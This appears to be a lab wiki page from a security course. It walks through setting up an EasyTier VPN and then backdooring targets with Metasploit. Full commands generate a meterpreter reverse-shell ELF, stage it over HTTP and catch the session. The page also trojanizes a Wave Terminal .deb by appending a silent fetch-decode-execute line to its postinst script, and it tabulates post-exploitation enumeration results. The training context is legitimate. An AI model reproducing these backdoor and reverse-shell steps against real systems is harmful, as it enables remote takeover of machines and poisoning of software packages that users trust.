- [[Home]]
# Setting up EasyTier
### Download from the EasyTier Github releases page
Download this zip file onto your linux VM:<br>
https://github.com/EasyTier/EasyTier/releases/download/v2.7.0/easytier-linux-x86_64-v2.7.0.zip

Unzip:
```
cd ~/Downloads
unzip easytier-linux-x86_64-v2.7.0.zip
```

Move needed files to correct directory:
```
sudo mkdir -p /opt/easytier
sudo mv easytier-core easytier-cli /opt/easytier
```

Get your service file from: https://tinyurl.com/vk3daf49<br>

Copy it to systemd:
```
cp ~/Downloads/first.last-easytier.service /etc/systemd/system/easytier.service
```

Reload systemd and start Easytier:
```
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```

Verify easytier works:
```
sudo /opt/easytier/easytier-cli peer
```
Expected output:<br>
<img width="815" height="144" alt="{8FDF219C-2481-4B6D-9F46-A01D30F919CC}" src="https://github.com/user-attachments/assets/2ed38a3f-7496-4bd6-8f81-f5a8183148c4" />

You should now be able to ssh to your machine

# Backdoor an Application
Generate payload on Kali and start staging:
```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f elf -o backdoor
python3 -m http.server 8000
```

Set a handler in a second terminal:
```
msfconsole -q 
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.60
set LPORT 4444
set ExitOnSession false
run -j
```

On your container, download the backdoor:
```
curl http://192.168.77.60:8000/backdoor -o /tmp/backdoor
chmod +x /tmp/backdoor
/tmp/backdoor &
```

Back on Kali, open the session:
```
sessions -i 1
sysinfo
```

Session starting and sysinfo (hostname equivalent) output:<br>
<img width="867" height="220" alt="image" src="https://github.com/user-attachments/assets/b1e4c9a8-2b83-44fc-8ace-f9e59ae82a1c" />


Enum table:

| Command | Worked? | Notes |
| -- | -- | -- |
`sysinfo` | Y | hostname (ws-02), OS (Ubuntu 22.04), arch (x64)
`getuid` | Y | Gives the current user (bthomas)
`ps` | Y | Currently running processes (apache, sshd, postgres, etc.)
`hashdump` | N | `hashdump` requires priv extension which is not supported on this meterpreter type.
`run post/multi/recon/local_exploit_suggester` | Y | Scans target system for local privilege escalation methods available to the user. `/persistence/init_systemd`, `/persistence/motd`, `/local/pkexec`, `/local/su_login`, and `/persistence/bash_profile` are available.
`shell` | Y | Drops into a bash shell
 
# Backdoor a .deb package
On your container, download Wave Terminal:
```
wget https://github.com/wavetermdev/waveterm/releases/download/v0.14.5/waveterm-linux-amd64-0.14.5.deb
```

Unpack:
```
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/DEBIAN/
ls
```
Confirmation:<br>
<img width="751" height="122" alt="image" src="https://github.com/user-attachments/assets/a90c89fd-eb86-4b6a-bcf6-4ebf56c6c554" /><br>
On Kali, base64-encode your backdoor and serve it:
```
base64 ~/Desktop/backdoor > ~/Desktop/y.b
```
On the container, edit postinst:
```
nano postinst
# Scroll to the very end of the file and add this as the last line:
curl --silent http://192.168.77.60:8080/y.b -o /tmp/y.b && base64 -d /tmp/y.b > /dev/shm/runrun && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 & >/dev/null 2>&1 \&
```
postinst after editing:<br>
<img width="827" height="372" alt="{5B432F77-2476-44A9-919B-6B04C1549C6F}" src="https://github.com/user-attachments/assets/9deef4a5-4305-4e4c-a72e-de6710e0bda5" /><br>

Backup and rebuild:
```
cd ../..
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
dpkg-deb -b waveterm-linux-amd64-0.14.5
```
Make sure your metasploit listener is still running.<br>
Switch to a sudo user:
```
su - tcarpenter
# Same password
```

Install on container:<br>
```
sudo dpkg -i /home/bthomas/waveterm-linux-amd64-0.14.5.deb
```

Clean up:
```
sudo rm -f /home/bthomas/dev/shm/runrun
```

# Stolen Credentials: ssh_login

# Verify, Document, Clean Up